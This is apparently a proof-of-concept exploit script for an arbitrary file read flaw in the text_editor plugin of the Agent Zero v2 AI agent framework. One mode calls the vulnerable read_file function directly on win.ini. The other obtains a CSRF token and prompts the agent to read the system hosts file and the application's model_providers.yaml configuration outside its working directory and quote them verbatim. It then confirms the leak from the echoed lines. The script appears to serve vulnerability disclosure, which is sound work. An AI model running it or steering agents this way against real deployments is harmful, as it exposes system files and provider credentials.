# -*- coding: utf-8 -*-
"""
exp_v2_file_read.py -- V2 text_editor arbitrary file read reproduction exp [real-payload version]
==============================================================================================
sink: plugins/_text_editor/helpers/file_ops.py:27 (is_binary internal open)
      plugins/_text_editor/helpers/file_ops.py:108 (read_file internal open)
chain: TextEditor.execute -> _read -> read_file -> expanduser (no fence)
       -> is_binary/open (arbitrary path) -> content echoed

Real payloads: read sensitive/system files that already exist on the target machine (not created by the exp) --
  1) C:/Windows/System32/drivers/etc/hosts (system file, real content)
  2) <A0_HOME>/conf/model_providers.yaml (application real configuration)
Content is echoed via the LLM -- the payload effect is exactly the vulnerability: arbitrary file read / information disclosure.

Unit mode (--unit): directly call target code read_file to read C:/Windows/win.ini (real system file).

Prerequisites (LLM mode): local Agent Zero v2 is running and the model gateway is available.
Usage:
    python exp_v2_file_read.py           # LLM mode: read real system/config files and echo
    python exp_v2_file_read.py --unit    # unit mode: call read_file directly (deterministic)
Environment variables:
    TARGET=http://127.0.0.1:5000
    A0_HOME=<agent-zero-main source root>
    AGENTZERO_PY=<agentzero environment python>
"""
import os
import subprocess
import sys
import uuid

import requests

TARGET = os.environ.get("TARGET", "http://127.0.0.1:5000")
A0_HOME = os.environ.get("A0_HOME", r"C:\agent-zero\agent-zero-main")
AGENTZERO_PY = os.environ.get("AGENTZERO_PY", os.path.join(
    os.environ.get("CONDA_PREFIX") or r"C:\miniconda3",
    "envs", "agentzero", "python.exe"))
HTTP_TIMEOUT = int(os.environ.get("EXP_HTTP_TIMEOUT", "20"))
LLM_TIMEOUT = int(os.environ.get("EXP_LLM_TIMEOUT", "150"))

# Real payload targets (files that already exist on the target machine, not created by the exp)
HOSTS = "C:/Windows/System32/drivers/etc/hosts"
A0_CONF = os.path.join(A0_HOME, "conf", "model_providers.yaml")


def first_lines(path, n=3, skip_comments=True):
    """Take the first n identifiable lines of a file, used for result verification."""
    out = []
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as f:
            for line in f:
                s = line.strip()
                if not s or (skip_comments and s.startswith(("#", ";", "//"))):
                    continue
                out.append(s)
                if len(out) >= n:
                    break
    except OSError:
        pass
    return out


def unit_mode():
    """Unit mode: directly call target code read_file to read a real system file (no LLM/server)."""
    print("=" * 72)
    print("[V2-Unit] read_file has no path check -- deterministic verification (real system file)")
    print("=" * 72)
    print("Directly call target code plugins._text_editor.helpers.file_ops.read_file")
    code = (
        "import sys; sys.path.insert(0, r'%s');"
        "from plugins._text_editor.helpers.file_ops import read_file;"
        "r = read_file(r'C:/Windows/win.ini', line_from=1, line_to=5);"
        "print('error=', repr(r['error']));"
        "print('content=', repr(r['content'][:100]))" % A0_HOME
    )
    r = subprocess.run([AGENTZERO_PY, "-c", code],
                       capture_output=True, text=True, timeout=60)
    print(r.stdout.strip() or r.stderr.strip()[-500:])
    ok = "error= ''" in r.stdout and "fonts" in r.stdout
    print()
    print("[V2-Unit] Result:", "VULNERABLE -- arbitrary absolute path read, no workdir restriction"
          if ok else "Verification failed")
    return ok


def llm_mode():
    s = requests.Session()
    s.trust_env = False
    try:
        r = s.get(TARGET + "/api/health", timeout=5)
        assert r.status_code == 200
    except Exception:
        sys.exit("[!] Target not ready: %s (start run_ui.py first)" % TARGET)

    r = s.get(TARGET + "/api/csrf_token",
              headers={"Origin": TARGET}, timeout=HTTP_TIMEOUT)
    r.raise_for_status()
    token = r.json()["token"]

    print("=" * 72)
    print("[V2] text_editor arbitrary file read -- LLM mode [real payload]")
    print("=" * 72)
    print("sink: plugins/_text_editor/helpers/file_ops.py:27 (is_binary open)")
    print("chain: TextEditor.execute -> _read -> read_file -> is_binary -> open")
    print("Real payload targets (out-of-workdir, both are real existing files):")
    print("  1) %s (system file)" % HOSTS)
    print("  2) %s (application configuration)" % A0_CONF.replace("\\", "/"))

    # Local pre-read for result verification (response should echo these contents)
    expect = first_lines(HOSTS, 3) + first_lines(A0_CONF, 3)
    prompt = ("Use the text_editor tool with action=read to read these two files "
              "and quote their full content verbatim: %s and %s. "
              "Do NOT use the terminal or code execution tool."
              % (HOSTS, A0_CONF.replace("\\", "/")))
    print()
    print(">>> POST /api/message (LLM mode: induce text_editor to read)")
    print(">>> Prompt: %s" % prompt)
    try:
        r = s.post(TARGET + "/api/message",
                   json={"text": prompt, "context": uuid.uuid4().hex[:12]},
                   headers={"Origin": TARGET, "X-CSRF-Token": token,
                            "Content-Type": "application/json"},
                   timeout=LLM_TIMEOUT)
    except Exception as exc:
        print("<<< Error: %s: %s" % (type(exc).__name__, str(exc)[:200]))
        sys.exit(2)
    body = r.text
    print("<<< HTTP %s | %s" % (r.status_code, body[:2000]))
    print()

    # Verdict: response echoes real file content
    echoed = [e for e in expect if e and e in body]
    ok = r.status_code == 200 and len(echoed) >= 2
    print("[V2] Real-content echo verification: %d/%d lines matched" % (len(echoed), len(expect)))
    for e in echoed:
        print("   Matched line: %s" % e[:80])
    print("[V2] Result:", "VULNERABLE -- out-of-workdir real file content read and echoed" if ok
          else "Echo not captured (see response above)")
    return ok


def main():
    if "--unit" in sys.argv:
        ok = unit_mode()
    else:
        ok = llm_mode()
    sys.exit(0 if ok else 3)


if __name__ == "__main__":
    main()